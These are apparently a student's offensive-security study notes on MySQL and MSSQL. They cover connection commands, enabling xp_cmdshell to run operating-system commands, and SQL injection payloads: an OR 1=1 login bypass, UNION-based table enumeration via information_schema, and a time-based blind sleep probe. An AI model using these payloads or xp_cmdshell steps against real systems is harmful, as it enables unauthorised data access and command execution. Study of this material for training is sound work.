the suffering is finally over 

MYSQL
- basic operations
	- select
		- informative
			- version()/@@version
			- system_user()
		- mysql
			- user
			- authentication string - user password stored and encrypted with [[Caching-SHA-256 algorithm]]
	- show
		- databases
- accessing sql system
	- `mysql -u <user> -p'<pass>' -h ip_addr -p 3306(default) --skip-ssl-verify-server-cert`
		- --skip-ssl-verify-server-cert - disable ssl encryption

Impacket (python framework for )

MSSQL (window native sql ecosystem)
- sys - sys admin, stores all internal system metadata and catalog
	- catalog - dbs of system information
		- sys.databases
		- sys.tables
		- sys.columns
		- sys.sql_logins
	- system views 
		- select name from master.sys.system_views;
- dbo - database owner, table specific metadata and database
	- databases - actual data
		- EXEC sp_tables @table_type = "'TABLE'"; - show tables
		- EXEC sp_help 'your_table_name';
- accessing sql system
	- `impacket-mssqlclient <name>:<pass>@ip_addr -windows-auth`
- show databases
	- select name form sys.databases
- running commands
	- EXECUTE sp_configure 'show advance options' , 1; - (enable adv opt)
	- RECONFIGURE - (comfirm and install)
	- EXECUTE sp_configure 'xp_cmdshell', 1; - ( enable command running)
	- RECONFIGURE - (comfirm and install)
### SQLi
- sql vuln are usually found using [[sqlmap]]
injection structure
- {condition} --(comment seperator) //(comment)
- standard
	- ' OR 1=1 -- // (auth bypass given username)
- error based 
	- ' OR 1=1 in (command) -- //
- union based
	- ' ORDER BY 1 -- // (column enum)
		- increment 1 slowly until errors 
		- thats x+1 number of columns
	- ' OR 1=1 UNION SELECT (field) from (table) -- //
		- note : the number of column has to be valid for union 
		- `' UNION SELECT 1,2,..,x-1, <command> -- //` 
			- `GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()`
				- table_schema = database() - user created database
				- group_concat(table_name) - csv output instead of rows
				- `LIKE %%` - enum
			- common commands
				- database()
				- user()
				- version()
- Blind (boolean based)
	- time based 
```
offsec'                              ← closes the string, like before
AND IF(1=1, sleep(3), 'false')       ← the conditional probe
-- //                                ← comment out the rest
```
### Manual and automated code execution
- 